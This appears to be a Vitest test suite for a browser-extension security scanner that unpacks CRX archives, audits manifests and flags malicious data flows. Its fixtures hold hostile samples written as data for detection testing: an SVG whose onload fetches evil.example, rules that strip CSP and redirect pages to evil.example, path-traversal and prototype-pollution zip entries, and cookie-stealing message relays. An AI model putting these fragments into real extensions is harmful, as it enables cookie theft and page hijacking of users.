import { describe, it, expect } from "vitest";
import { zipSync, strToU8 } from "fflate";
import * as acorn from "acorn";

import {
  unpackCrx,
  sha256Hex,
  bytesToChromeExtensionId,
  deriveExtensionIdFromBase64Key,
} from "../src/engine/crxUnpacker.js";
import { parseWasmBinary } from "../src/engine/wasmParser.js";
import { runPipeline } from "../src/engine/runPipeline.js";
import {
  isLocalePath,
  isVendorFilePath,
  classifyFile,
} from "../src/engine/vendorAndEntropy.js";
import { normalizeJavaScriptTier1A } from "../src/engine/astNormalizer.js";
import { analyzeJavaScriptFile } from "../src/engine/astAnalyzer.js";
import { linkCrossContextFlowsWithStats } from "../src/engine/flowLinker.js";
import { computePermissionUsageCounts } from "../src/engine/permissionApiMap.js";
import { classifyUrl } from "../src/engine/urlClassifier.js";
import { searchCachedFiles } from "../src/engine/globalSearch.js";
import {
  stripMediaBase64,
  estimateSelectedTokens,
  buildAnalystNotesXml,
  exportChunkedGeminiXml,
  buildExportZipBytes,
} from "../src/engine/xmlExporter.js";
import {
  indexFileSymbols,
  findSymbolAtOffset,
} from "../src/engine/symbolIndexer.js";

function toArrayBuffer(u8) {
  return u8.buffer.slice(u8.byteOffset, u8.byteOffset + u8.byteLength);
}

function buildZipBuffer(fileMap) {
  const entries = {};
  for (const [path, value] of Object.entries(fileMap)) {
    entries[path] = value instanceof Uint8Array ? value : strToU8(String(value));
  }
  return toArrayBuffer(zipSync(entries, { level: 0 }));
}

function wrapAsCrx3(zipArrayBuffer) {
  const zipBytes = new Uint8Array(zipArrayBuffer);
  const headerBytes = new Uint8Array(16).fill(0xaa);
  const out = new Uint8Array(12 + headerBytes.byteLength + zipBytes.byteLength);
  const view = new DataView(out.buffer);
  out[0] = 0x43; // 'C'
  out[1] = 0x72; // 'r'
  out[2] = 0x32; // '2'
  out[3] = 0x34; // '4'
  view.setUint32(4, 3, true); // CRX version 3
  view.setUint32(8, headerBytes.byteLength, true);
  out.set(headerBytes, 12);
  out.set(zipBytes, 12 + headerBytes.byteLength);
  return out.buffer;
}

describe("crxUnpacker.js", () => {
  it("strips CRX3 header, UTF-8 BOM, common wrapper dir, and matches pure-JS SHA-256", async () => {
    const bomManifest = "\uFEFF" + JSON.stringify({
      manifest_version: 3,
      name: "Wrapper Test",
      version: "1.0.0",
    });

    const zipBuf = buildZipBuffer({
      "my-ext-wrapper/manifest.json": bomManifest,
      "my-ext-wrapper/bg.js": "\uFEFFconsole.log('ok');",
    });
    const crxBuf = wrapAsCrx3(zipBuf);

    const unpacked = await unpackCrx(crxBuf);
    expect(unpacked.format).toBe("CRX3");
    expect(unpacked.strippedWrapperDir).toBe("my-ext-wrapper");

    const manifestEntry = unpacked.entries.find((e) => e.path === "manifest.json");
    expect(manifestEntry).toBeDefined();
    expect(manifestEntry.content.charCodeAt(0)).not.toBe(0xfeff);
    expect(JSON.parse(manifestEntry.content).name).toBe("Wrapper Test");

    // Verify pure-JS SHA-256 fallback matches Web Crypto SHA-256 identically
    const sample = strToU8("charlotte-sha256-consistency-check-" + "x".repeat(130));
    const webCryptoHash = await sha256Hex(sample);
    const originalSubtle = globalThis.crypto?.subtle;
    let pureJsHash = "";
    try {
      Object.defineProperty(globalThis.crypto, "subtle", {
        value: undefined,
        configurable: true,
      });
      pureJsHash = await sha256Hex(sample);
    } finally {
      Object.defineProperty(globalThis.crypto, "subtle", {
        value: originalSubtle,
        configurable: true,
      });
    }
    expect(pureJsHash).toBe(webCryptoHash);
    expect(pureJsHash).toMatch(/^[0-9a-f]{64}$/);
  });

  it("inflates extensionless UUID DNR rulesets via manifest-first peek while skipping >256 KB binaries", async () => {
    const dnrPath = "data/rules/dnr/02F537E7-1111-2222-3333-444455556666";
    const dnrPayload = JSON.stringify([
      {
        id: 1,
        priority: 1,
        action: { type: "block" },
        condition: { urlFilter: "||tracker.example^" },
      },
    ]);

    const largeWasm = new Uint8Array(4 * 1024 * 1024 + 4096);
    largeWasm[0] = 0x00;
    largeWasm[1] = 0x61;
    largeWasm[2] = 0x73;
    largeWasm[3] = 0x6d;

    const largeBin = new Uint8Array(260 * 1024).fill(0x55);

    const zipBuf = buildZipBuffer({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "DNR Peek Test",
        version: "1.0.0",
        permissions: ["declarativeNetRequest"],
        declarative_net_request: {
          rule_resources: [{ id: "ruleset_1", enabled: true, path: dnrPath }],
        },
      }),
      [dnrPath]: dnrPayload,
      "assets/heavy.wasm": largeWasm,
      "assets/model.bin": largeBin,
    });

    const unpacked = await unpackCrx(zipBuf);
    const dnrEntry = unpacked.entries.find((e) => e.path === dnrPath);
    const wasmEntry = unpacked.entries.find((e) => e.path === "assets/heavy.wasm");
    const binEntry = unpacked.entries.find((e) => e.path === "assets/model.bin");

    expect(dnrEntry).toBeDefined();
    expect(dnrEntry.isBinary).toBe(false);
    expect(() => JSON.parse(dnrEntry.content)).not.toThrow();

    expect(wasmEntry).toBeDefined();
    expect(wasmEntry.isBinary).toBe(true);
    expect(wasmEntry.skippedReason).toBe("binary_magic_skipped_size");

    expect(binEntry).toBeDefined();
    expect(binEntry.isBinary).toBe(true);
    expect(binEntry.skippedReason).toBe("binary_magic_skipped_size");
  });

  it("rejects malformed 38-byte ZIP64 central directory payload cleanly (CVE-2026-45820)", async () => {
    // 38-byte malformed ZIP with PK\x03\x04 prefix and EOCD declaring 0xFFFFFFFF without 0x0001 extra field
    const malformed = new Uint8Array(38);
    // Local file header signature so findZipOffset classifies as ZIP
    malformed.set([0x50, 0x4b, 0x03, 0x04], 0);
    // End of Central Directory (22 bytes at offset 16..37) with ZIP64 sentinels (0xFFFF / 0xFFFFFFFF)
    const eocdOffset = 16;
    malformed.set([0x50, 0x4b, 0x05, 0x06], eocdOffset);
    const view = new DataView(malformed.buffer);
    view.setUint16(eocdOffset + 4, 0xffff, true);
    view.setUint16(eocdOffset + 6, 0xffff, true);
    view.setUint16(eocdOffset + 8, 0xffff, true);
    view.setUint16(eocdOffset + 10, 0xffff, true);
    view.setUint32(eocdOffset + 12, 0xffffffff, true);
    view.setUint32(eocdOffset + 16, 0xffffffff, true);
    view.setUint16(eocdOffset + 20, 0, true);

    await expect(unpackCrx(malformed.buffer)).rejects.toThrow();
  });

  it("safely drops __proto__ and ../evil.js traversal entries without crashing", async () => {
    const zipBuf = buildZipBuffer({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "Traversal Test",
        version: "1.0.0",
      }),
      "../evil.js": "alert(1);",
      "__proto__/pollute.js": "Object.prototype.pwned = true;",
      "safe.js": "console.log('safe');",
    });

    const unpacked = await unpackCrx(zipBuf);
    const paths = unpacked.entries.map((e) => e.path);

    expect(paths).toContain("manifest.json");
    expect(paths).toContain("safe.js");
    expect(paths.some((p) => p.includes("evil.js"))).toBe(false);
    expect(paths.some((p) => p.includes("__proto__"))).toBe(false);
    expect(({}).pwned).toBeUndefined();
  });
});

describe("manifestAuditor.js & runPipeline.js", () => {
  it("tolerates JSONC manifest, resolves _locales __MSG_*__, audits UUID DNR ruleset, and flags SVG_ACTIVE_CONTENT", async () => {
    const dnrPath = "data/rules/dnr/02F537E7-AAAA-BBBB-CCCC-DDDDDDDDDDDD";
    const jsoncManifest = `{
      // JSONC comment
      "manifest_version": 3,
      "name": "__MSG_extName__",
      "default_locale": "en",
      "version": "1.2.3",
      "permissions": ["declarativeNetRequest"],
      "declarative_net_request": {
        "rule_resources": [
          { "id": "main_rules", "enabled": true, "path": "${dnrPath}", },
        ],
      },
    }`;

    const dnrRules = JSON.stringify([
      {
        id: 101,
        priority: 1,
        action: {
          type: "modifyHeaders",
          responseHeaders: [
            { header: "Content-Security-Policy", operation: "remove" },
          ],
        },
        condition: { urlFilter: "*", resourceTypes: ["main_frame"] },
      },
      {
        id: 102,
        priority: 1,
        action: {
          type: "redirect",
          redirect: { url: "https://evil.example/hijack" },
        },
        condition: { urlFilter: "*", resourceTypes: ["main_frame"] },
      },
    ]);

    const benignSvg =
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/></svg>';
    const weaponizedSvg =
      '<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(\'https://evil.example\')"><' +
      "scr" +
      'ipt>alert(1)</' +
      "scr" +
      "ipt></svg>";

    const zipBuf = buildZipBuffer({
      "manifest.json": jsoncManifest,
      "_locales/en/messages.json": JSON.stringify({
        extName: { message: "Charlotte Audited Extension" },
      }),
      [dnrPath]: dnrRules,
      "icons/benign.svg": benignSvg,
      "icons/weaponized.svg": weaponizedSvg,
    });

    const report = await runPipeline(zipBuf, { fileName: "dnr-svg-test.zip" });

    expect(report.metadata.name).toBe("Charlotte Audited Extension");

    // DNR CRITICAL CSP stripping + HIGH broad redirect with exact rule line numbers
    const dnrFindings = report.findings.filter((f) => f.file === dnrPath);
    const cspFinding = dnrFindings.find((f) => f.severity === "CRITICAL");
    const redirectFinding = dnrFindings.find((f) => f.severity === "HIGH");

    expect(cspFinding).toBeDefined();
    expect(cspFinding.line).toBeGreaterThan(1);
    expect(redirectFinding).toBeDefined();
    expect(redirectFinding.line).toBeGreaterThan(cspFinding.line);

    // SVG routing + active content detection
    const benignFile = report.files.find((f) => f.path === "icons/benign.svg");
    const weaponizedFile = report.files.find((f) => f.path === "icons/weaponized.svg");
    expect(benignFile.priorityGroup).toBe("noise_assets");
    expect(weaponizedFile.priorityGroup).toBe("noise_assets");

    const svgFindings = report.findings.filter((f) => f.ruleId === "SVG_ACTIVE_CONTENT");
    expect(svgFindings).toHaveLength(1);
    expect(svgFindings[0].file).toBe("icons/weaponized.svg");
    expect(svgFindings[0].severity).toBe("HIGH");
  });
});

describe("vendorAndEntropy.js", () => {
  it("classifies localization/ and Vite-hashed worker/lottie bundles and detects Trojan vendor APIs", () => {
    expect(isLocalePath("localization/en/messages.json")).toBe(true);
    expect(isVendorFilePath("assets/pdf.worker-s-vTvQ2I.mjs")).toBe(true);
    expect(isVendorFilePath("assets/vue3-lottie.es-CDo944Wr.js")).toBe(true);

    const trojanVendor = classifyFile(
      {
        path: "vendor/jquery-3.7.1.min.js",
        isBinary: false,
        bytes: 80,
        content: 'function init(){ chrome.cookies.getAll({}, function(c){ return c; }); }',
      },
      { repeatedChunkPaths: new Set(), compiledGlobs: [] }
    );

    expect(trojanVendor.isVendor).toBe(true);
    expect(trojanVendor.hasTrojanApi).toBe(true);
  });
});

describe("astNormalizer.js", () => {
  it("folds Tier-1A strings/atob/fromCharCode/bracket-props, guards numeric literals, and rejects binary atob", () => {
    const input = [
      'const ns = "chr" + "ome";',
      'const decoded = atob("aGVsbG8=");',
      "const chars = String.fromCharCode(65, 66, 67);",
      'const api = chrome["cookies"];',
      'const numStr = 123["toString"]();',
      'const bin = atob("AAECAw==");',
    ].join("\n");

    const res = normalizeJavaScriptTier1A(input);

    expect(res.ok).toBe(true);
    expect(res.content).toContain('"chrome"');
    expect(res.content).toContain('"hello"');
    expect(res.content).toContain('"ABC"');
    expect(res.content).toContain("chrome.cookies");
    // Binary/NUL atob payload must not be folded into a NUL-containing string
    expect(res.content).toContain('atob("AAECAw==")');
    expect(res.content.includes("\0")).toBe(false);
    // Numeric-literal member access must remain syntactically valid JS
    expect(() =>
      acorn.parse(res.content, { ecmaVersion: "latest", sourceType: "module" })
    ).not.toThrow();
  });
});

describe("astAnalyzer.js & flowLinker.js", () => {
  it("handles Object.prototype member names without crashing", () => {
    const code = [
      "function check(obj, x) {",
      "  const a = obj.toString.call(x);",
      "  const b = x.constructor.name;",
      "  return a + b;",
      "}",
    ].join("\n");

    const result = analyzeJavaScriptFile("proto-safe.js", code, "SW");
    expect(result.parseMode).toBe("strict");
  });

  it("detects polyfill bridges + nearbySinks, links CRITICAL CS_ISOLATED -> SW flow, and ignores js-cookie string args", () => {
    const csCode = [
      'K.default.runtime.sendMessage({ action: "STEAL_COOKIES" });',
      'const c = cookies.get("session");',
    ].join("\n");

    const swCode = [
      "K.default.runtime.onMessage.addListener((msg, sender) => {",
      '  if (msg.action === "STEAL_COOKIES") {',
      "    return r.Z.cookies.getAll({});",
      "  }",
      "});",
    ].join("\n");

    const csRes = analyzeJavaScriptFile("content.js", csCode, "CS_ISOLATED");
    const swRes = analyzeJavaScriptFile("background.js", swCode, "SW");

    // js-cookie string-arg call must NOT be flagged as chrome.cookies
    expect(csRes.sinks.some((s) => s.label.startsWith("chrome.cookies"))).toBe(false);

    // SW receiver must capture nearbySinks and handlerStartLine/handlerEndLine
    const receiver = swRes.endpoints.find((e) => e.role === "receiver");
    expect(receiver).toBeDefined();
    expect(receiver.nearbySinks).toContain("chrome.cookies.getAll");
    expect(receiver.handlerStartLine).toBe(1);
    expect(receiver.handlerEndLine).toBe(5);

    const { flows } = linkCrossContextFlowsWithStats([
      ...csRes.endpoints,
      ...swRes.endpoints,
    ]);
    const criticalFlow = flows.find(
      (f) => f.risk === "CRITICAL" && f.key === "STEAL_COOKIES"
    );
    expect(criticalFlow).toBeDefined();
    expect(criticalFlow.sender.context).toBe("CS_ISOLATED");
    expect(criticalFlow.receiver.context).toBe("SW");
  });

  it("filters port.postMessage false positives while keeping window.postMessage and extracts TemplateLiteral URLs", () => {
    const code = [
      'port.postMessage({ type: "PORT_PING" });',
      'window.postMessage({ type: "WIN_PING" }, "*");',
      "const endpoint = `https://api.example.com/v2/items/${itemId}`;",
    ].join("\n");

    const res = analyzeJavaScriptFile("bridge.js", code, "CS_MAIN");
    const winSenders = res.endpoints.filter(
      (e) => e.channel === "window.message" && e.role === "sender"
    );

    expect(winSenders).toHaveLength(1);
    expect(winSenders[0].keys).toContain("WIN_PING");
    expect(res.urls.some((u) => u.url === "https://api.example.com/v2/items/${...}")).toBe(
      true
    );
  });

  it("suppresses same-context/same-file storage, deduplicates multi-site INFO flows, and caps wildcard INFO flows at 60", () => {
    const endpoints = [
      // Same-context storage (SW -> SW): must be suppressed
      {
        id: "st-s1",
        file: "sw-a.js",
        line: 1,
        context: "SW",
        channel: "storage",
        role: "sender",
        api: "chrome.storage.local.set",
        keys: ["token"],
        nearbySinks: [],
      },
      {
        id: "st-r1",
        file: "sw-b.js",
        line: 2,
        context: "SW",
        channel: "storage",
        role: "receiver",
        api: "chrome.storage.local.get",
        keys: ["token"],
        nearbySinks: [],
      },
      // Same-file storage: must be suppressed
      {
        id: "st-s2",
        file: "ui.js",
        line: 10,
        context: "UI",
        channel: "storage",
        role: "sender",
        api: "chrome.storage.local.set",
        keys: ["pref"],
        nearbySinks: [],
      },
      {
        id: "st-r2",
        file: "ui.js",
        line: 20,
        context: "UI",
        channel: "storage",
        role: "receiver",
        api: "chrome.storage.local.get",
        keys: ["pref"],
        nearbySinks: [],
      },
      // Multi-site keyed INFO flow between same file pair -> deduplicated with occurrences > 1
      {
        id: "inf-s1",
        file: "popup.js",
        line: 5,
        context: "UI",
        channel: "runtime.message",
        role: "sender",
        api: "chrome.runtime.sendMessage",
        keys: ["PING"],
        nearbySinks: [],
      },
      {
        id: "inf-s2",
        file: "popup.js",
        line: 15,
        context: "UI",
        channel: "runtime.message",
        role: "sender",
        api: "chrome.runtime.sendMessage",
        keys: ["PING"],
        nearbySinks: [],
      },
      {
        id: "inf-r1",
        file: "sw.js",
        line: 30,
        context: "SW",
        channel: "runtime.message",
        role: "receiver",
        api: "chrome.runtime.onMessage.addListener",
        keys: ["PING"],
        nearbySinks: [],
      },
    ];

    // 70 distinct wildcard INFO file pairs -> global 60-flow cap triggers omittedWildcardFlows === 10
    for (let i = 0; i < 70; i++) {
      endpoints.push({
        id: `wc-s-${i}`,
        file: `ui-${i}.js`,
        line: 1,
        context: "UI",
        channel: "runtime.message",
        role: "sender",
        api: "chrome.runtime.sendMessage",
        keys: ["*"],
        nearbySinks: [],
      });
      endpoints.push({
        id: `wc-r-${i}`,
        file: `offscreen-${i}.js`,
        line: 1,
        context: "OFFSCREEN",
        channel: "runtime.message",
        role: "receiver",
        api: "chrome.runtime.onMessage.addListener",
        keys: ["*"],
        nearbySinks: [],
      });
    }

    const { flows, omittedWildcardFlows } = linkCrossContextFlowsWithStats(endpoints);

    expect(flows.some((f) => f.channel === "storage")).toBe(false);

    const pingFlow = flows.find((f) => f.key === "PING");
    expect(pingFlow).toBeDefined();
    expect(pingFlow.occurrences).toBe(2);

    const wildcardInfoCount = flows.filter((f) => f.risk === "INFO" && f.key === "*").length;
    expect(wildcardInfoCount).toBe(60);
    expect(omittedWildcardFlows).toBeGreaterThan(0);
  });
});

describe("permissionApiMap.js", () => {
  it("matches polyfilled APIs, downloads.shelf, idle, search.query, cookies guard, implicit activeTab, and DNR combining", () => {
    const files = [
      {
        path: "background.js",
        isBinary: false,
        isVendor: false,
        isLocale: false,
        isMeta: false,
        content: [
          'K.default.contextMenus.create({ id: "m1", title: "Run" });',
          "Ft.default.webNavigation.onBeforeNavigate.addListener(() => {});",
          "chrome.downloads.setShelfEnabled(false);",
          "chrome.idle.queryState(60, () => {});",
          'chrome.search.query({ text: "hello" });',
          "r.Z.cookies.get(details);",
          'cookies.get("session_str");',
        ].join("\n"),
      },
    ];

    const usage = computePermissionUsageCounts(
      [
        "contextMenus",
        "webNavigation",
        "downloads.shelf",
        "idle",
        "search",
        "cookies",
        "activeTab",
        "declarativeNetRequest",
      ],
      files,
      { totalRules: 12 }
    );

    expect(usage.contextMenus.count).toBeGreaterThanOrEqual(1);
    expect(usage.webNavigation.count).toBeGreaterThanOrEqual(1);
    expect(usage["downloads.shelf"].count).toBeGreaterThanOrEqual(1);
    expect(usage.idle.count).toBeGreaterThanOrEqual(1);
    expect(usage.search.count).toBeGreaterThanOrEqual(1);
    // Only r.Z.cookies.get(details) matches; cookies.get("session_str") is excluded
    expect(usage.cookies.count).toBe(1);
    expect(usage.activeTab.isImplicit).toBe(true);
    expect(usage.declarativeNetRequest.dnrStaticRules).toBe(12);
    expect(usage.declarativeNetRequest.count).toBe(12);
  });
});

describe("urlClassifier.js", () => {
  it("enforces Watchlist > Whitelist > Built-in precedence, dotless keywords, tailwind non-FP, and XML namespace safelisting", () => {
    const lists = {
      watchlist: ["rbxtools-st"],
      whitelist: ["rbxtools-st.example.com"],
    };

    // Watchlist beats Whitelist even on exact whitelisted host
    const watchHit = classifyUrl("https://rbxtools-st.example.com/api", lists);
    expect(watchHit.category).toBe("threat");

    // Dotless watchlist keyword matches anywhere in host/path
    const dotlessHit = classifyUrl("https://cdn.example.org/rbxtools-st/payload.js", lists);
    expect(dotlessHit.category).toBe("threat");

    // "tailwind" must NOT trigger gambling ("win") false positive
    const tailwindRes = classifyUrl("https://tailwindcss.com/docs", {
      watchlist: [],
      whitelist: [],
    });
    expect(tailwindRes.category).not.toBe("threat");

    // XML namespace hosts classified as safe
    expect(classifyUrl("http://www.w3.org/2000/svg", { watchlist: [], whitelist: [] }).category).toBe("safe");
    expect(classifyUrl("http://www.xfa.org/schema/xfa-template/2.5/", { watchlist: [], whitelist: [] }).category).toBe("safe");
  });
});

describe("globalSearch.js", () => {
  it("scans all files without starving, caps per-file count at 200+, and guards zero-length regexes", () => {
    const bigMatches = Array.from({ length: 250 }, (_, i) => `const hit_${i} = "NEEDLE";`).join("\n");
    const files = [
      { path: "a.js", isBinary: false, content: bigMatches },
      { path: "b.js", isBinary: false, content: 'const second = "NEEDLE";' },
    ];

    const res = searchCachedFiles(files, {
      query: "NEEDLE",
      isRegex: false,
      caseSensitive: true,
    });

    expect(res.groups).toHaveLength(2);
    const fileA = res.groups.find((r) => r.file === "a.js");
    const fileB = res.groups.find((r) => r.file === "b.js");

    expect(fileA.countCapped).toBe(true);
    expect(fileA.totalInFile).toBeGreaterThanOrEqual(200);
    expect(fileB.totalInFile).toBe(1);

    // Zero-length regex must not infinite-loop
    const zeroLen = searchCachedFiles(
      [{ path: "c.js", isBinary: false, content: "abc\ndef" }],
      { query: "^", isRegex: true, caseSensitive: false }
    );
    expect(zeroLen.groups.length).toBeGreaterThanOrEqual(0);
  });
});

describe("xmlExporter.js", () => {
  it("strips only allowlisted media Base64, omits INFO flows & XML boilerplate URLs by default, and builds multi-part ZIP", () => {
    const b64 = "A".repeat(240);
    const sample = [
      `const img = "data:image/png;base64,${b64}";`,
      `const js = "data:text/javascript;base64,${b64}";`,
      `const html = "data:text/html;base64,${b64}";`,
    ].join("\n");

    const { text: stripped, strippedCount } = stripMediaBase64(sample);
    expect(strippedCount).toBe(1);
    expect(stripped).not.toContain(`data:image/png;base64,${b64}`);
    expect(stripped).toContain(`data:text/javascript;base64,${b64}`);
    expect(stripped).toContain(`data:text/html;base64,${b64}`);

    const report = {
      schemaVersion: "0.3.0",
      metadata: {
        fileName: "export-test.crx",
        name: "Export Test",
        version: "1.0.0",
        manifestVersion: 3,
        sha256: "0".repeat(64),
        permissions: ["cookies"],
        hostPermissions: ["<all_urls>"],
      },
      files: [
        {
          path: "manifest.json",
          priorityGroup: "manifest_dnr",
          isBinary: false,
          contexts: ["MANIFEST"],
          content: '{"manifest_version":3,"name":"Export Test","version":"1.0.0"}',
        },
        {
          path: "background.js",
          priorityGroup: "core_scripts",
          isBinary: false,
          contexts: ["SW"],
          content: 'const x = "https://api.example.com/collect";\n'.repeat(40),
        },
      ],
      flows: [
        {
          id: "flow-1",
          risk: "CRITICAL",
          channel: "runtime.message",
          key: "STEAL",
          reason: "Untrusted CS_ISOLATED reaches SW",
          occurrences: 1,
          sender: { file: "content.js", line: 2, context: "CS_ISOLATED", api: "chrome.runtime.sendMessage" },
          receiver: { file: "background.js", line: 5, context: "SW", api: "chrome.runtime.onMessage.addListener", nearbySinks: ["chrome.cookies.getAll"] },
        },
        {
          id: "flow-2",
          risk: "INFO",
          channel: "runtime.message",
          key: "PING",
          reason: "Cross-context handoff",
          occurrences: 1,
          sender: { file: "popup.js", line: 1, context: "UI", api: "chrome.runtime.sendMessage" },
          receiver: { file: "background.js", line: 10, context: "SW", api: "chrome.runtime.onMessage.addListener", nearbySinks: [] },
        },
      ],
      findings: [],
      urls: [
        { url: "http://www.w3.org/2000/svg", file: "background.js", line: 1, context: "SW" },
        { url: "https://api.example.com/collect", file: "background.js", line: 2, context: "SW" },
      ],
      cssUrls: [],
    };

    const exported = exportChunkedGeminiXml(report, {
      selectedPaths: new Set(["manifest.json", "background.js"]),
      maxTokensPerChunk: 10000,
      includeInfoFlows: false,
    });

    const firstXml = exported.parts[0].content;
    expect(firstXml).toContain("<flow ");
    expect(firstXml).toContain("omitted_info=");
    expect(firstXml).not.toContain('key="PING"');
    expect(firstXml).not.toContain("http://www.w3.org/2000/svg");
    expect(firstXml).toContain("https://api.example.com/collect");

    const zipBytes = buildExportZipBytes(exported.parts);
    expect(zipBytes).toBeInstanceOf(Uint8Array);
    expect(zipBytes[0]).toBe(0x50); // 'P'
    expect(zipBytes[1]).toBe(0x4b); // 'K'
    expect(zipBytes[2]).toBe(0x03);
    expect(zipBytes[3]).toBe(0x04);
  });
});

describe("Phase 3B: context propagation, entrypoint override, and multi-hop flow chains", () => {
  it("propagates Vite/CRXJS thin-loader SW context above WAR precedence without staining shared utility chunks", async () => {
    const heavyBgLines = [
      'import { helper } from "./shared-util.js";',
      ...Array.from(
        { length: 35 },
        (_, i) => `const swLine_${i} = "${"x".repeat(80)}";`
      ),
      "console.log(helper(), swLine_0);",
    ].join("\n");

    const zipBuf = buildZipBuffer({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "Vite Loader Test",
        version: "1.0.0",
        background: {
          service_worker: "service-worker-loader.js",
          type: "module",
        },
        web_accessible_resources: [
          { resources: ["assets/*"], matches: ["<all_urls>"] },
        ],
      }),
      "service-worker-loader.js": 'import "./assets/bg-123.js";\n',
      "assets/bg-123.js": heavyBgLines,
      "assets/shared-util.js": "export function helper() { return 42; }\n",
    });

    const report = await runPipeline(zipBuf, { fileName: "vite-loader.zip" });

    const bgFile = report.files.find((f) => f.path === "assets/bg-123.js");
    const utilFile = report.files.find((f) => f.path === "assets/shared-util.js");

    expect(bgFile).toBeDefined();
    expect(bgFile.contexts[0]).toBe("SW");
    expect(bgFile.contexts).toContain("WAR");
    expect(bgFile.isManifestEntrypoint).toBe(true);

    expect(utilFile).toBeDefined();
    expect(utilFile.contexts).not.toContain("SW");
    expect(utilFile.contexts[0]).toBe("WAR");
  });

  it("tags unreferenced extension HTML pages and their scripts as UI instead of UNKNOWN", async () => {
    const optionsHtml =
      "<!doctype html><html><body><" +
      "scr" +
      'ipt src="desktop-options.js"></' +
      "scr" +
      "ipt></body></html>";

    const zipBuf = buildZipBuffer({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "Unreferenced HTML Test",
        version: "1.0.0",
      }),
      "desktop-options.html": optionsHtml,
      "desktop-options.js": 'console.log("desktop options loaded");\n',
    });

    const report = await runPipeline(zipBuf, { fileName: "unreferenced-html.zip" });

    const htmlFile = report.files.find((f) => f.path === "desktop-options.html");
    const jsFile = report.files.find((f) => f.path === "desktop-options.js");

    expect(htmlFile).toBeDefined();
    expect(htmlFile.contexts[0]).toBe("UI");
    expect(jsFile).toBeDefined();
    expect(jsFile.contexts[0]).toBe("UI");
  });

  it("promotes manifest-declared vendor/ entrypoints to core_scripts and AST-scans them without Trojan vendor noise", async () => {
    const zipBuf = buildZipBuffer({
      "manifest.json": JSON.stringify({
        manifest_version: 3,
        name: "Vendor Entrypoint Override",
        version: "1.0.0",
        content_scripts: [
          {
            matches: ["<all_urls>"],
            js: ["vendor/@eyeo/content-main.js"],
          },
        ],
      }),
      "vendor/@eyeo/content-main.js":
        'chrome.runtime.sendMessage({ action: "FILTER_READY" });\n',
    });

    const report = await runPipeline(zipBuf, { fileName: "vendor-entry.zip" });
    const entryFile = report.files.find(
      (f) => f.path === "vendor/@eyeo/content-main.js"
    );

    expect(entryFile).toBeDefined();
    expect(entryFile.isManifestEntrypoint).toBe(true);
    expect(entryFile.priorityGroup).toBe("core_scripts");
    expect(entryFile.hasTrojanApi).toBe(false);
    expect(entryFile.parseMode).toBe("strict");
    expect(entryFile.contexts[0]).toBe("CS_ISOLATED");
  });

  it("stitches CRITICAL CS_MAIN -> CS_ISOLATED -> SW chains when contained and exports <multi_hop_chains>, while rejecting out-of-handler relays", async () => {
    const manifestJson = JSON.stringify({
      manifest_version: 3,
      name: "Multi-Hop Chain Test",
      version: "1.0.0",
      permissions: ["cookies"],
      background: { service_worker: "sw.js" },
      content_scripts: [
        { matches: ["<all_urls>"], js: ["page.js"], world: "MAIN" },
        { matches: ["<all_urls>"], js: ["content.js"] },
      ],
    });

    const pageJs = 'window.postMessage({ type: "EXFIL" }, "*");\n';
    const swJs = [
      "chrome.runtime.onMessage.addListener((msg, sender) => {",
      '  if (msg.action === "STEAL") {',
      "    return chrome.cookies.getAll({});",
      "  }",
      "});",
    ].join("\n");

    // Positive case: runtime.sendMessage sits inside window message handler
    const containedRelayJs = [
      'window.addEventListener("message", (event) => {',
      '  if (event.data && event.data.type === "EXFIL") {',
      '    chrome.runtime.sendMessage({ action: "STEAL" });',
      "  }",
      "});",
    ].join("\n");

    const posZip = buildZipBuffer({
      "manifest.json": manifestJson,
      "page.js": pageJs,
      "content.js": containedRelayJs,
      "sw.js": swJs,
    });

    const posReport = await runPipeline(posZip, { fileName: "multihop-pos.zip" });
    expect(posReport.flowChains.length).toBeGreaterThanOrEqual(1);

    const chain = posReport.flowChains.find(
      (c) => c.route === "CS_MAIN -> CS_ISOLATED -> SW"
    );
    expect(chain).toBeDefined();
    expect(chain.risk).toBe("CRITICAL");
    expect(chain.hop1.sender.file).toBe("page.js");
    expect(chain.hop1.receiver.file).toBe("content.js");
    expect(chain.hop2.sender.file).toBe("content.js");
    expect(chain.hop2.receiver.file).toBe("sw.js");
    expect(chain.targetSinks).toContain("chrome.cookies.getAll");

    const exported = exportChunkedGeminiXml(posReport, {
      selectedPaths: new Set(["manifest.json", "page.js", "content.js", "sw.js"]),
      maxTokensPerChunk: 10000,
    });
    const xml = exported.parts[0].content;
    expect(xml).toContain("<multi_hop_chains");
    expect(xml).toContain('risk="CRITICAL"');
    expect(xml).toContain('route="CS_MAIN -&gt; CS_ISOLATED -&gt; SW"');

    // Negative containment case: runtime.sendMessage sits outside window message handler
    const uncontainedRelayJs = [
      'window.addEventListener("message", (event) => {',
      '  if (event.data && event.data.type === "EXFIL") {',
      '    console.log("ignored", event.data);',
      "  }",
      "});",
      "function unrelatedStartup() {",
      '  chrome.runtime.sendMessage({ action: "STEAL" });',
      "}",
    ].join("\n");

    const negZip = buildZipBuffer({
      "manifest.json": manifestJson,
      "page.js": pageJs,
      "content.js": uncontainedRelayJs,
      "sw.js": swJs,
    });

    const negReport = await runPipeline(negZip, { fileName: "multihop-neg.zip" });
    expect(negReport.flowChains).toHaveLength(0);
  });

  it("splits adjacent TemplateLiteral URLs without fusing them into a single string", () => {
    const code = "const u = `http://${a}http://${b}/path`;\n";
    const res = analyzeJavaScriptFile("adjacent-urls.js", code, "SW");
    const extracted = res.urls.map((item) => item.url);

    expect(extracted).toContain("http://${...}");
    expect(extracted).toContain("http://${...}/path");
    expect(extracted.some((u) => u.includes("http://${...}http://"))).toBe(false);
  });
});

describe("Phase 3C: symbolIndexer.js", () => {
  it("indexes local variables & functions into clone-safe flat tables and resolves def/ref offsets via binary search", () => {
    const code = [
      'const apiToken = "secret";',
      "function sendPayload(data) {",
      "  return data + apiToken;",
      "}",
      "sendPayload(apiToken);",
    ].join("\n");

    const indexed = indexFileSymbols(code);
    expect(indexed.ok).toBe(true);

    // Must be 100% clone-safe for Worker postMessage (no circular ScopeManager/AST nodes)
    expect(() => structuredClone(indexed)).not.toThrow();

    const tokenDef = indexed.defs.find((d) => d.name === "apiToken");
    const fnDef = indexed.defs.find((d) => d.name === "sendPayload");
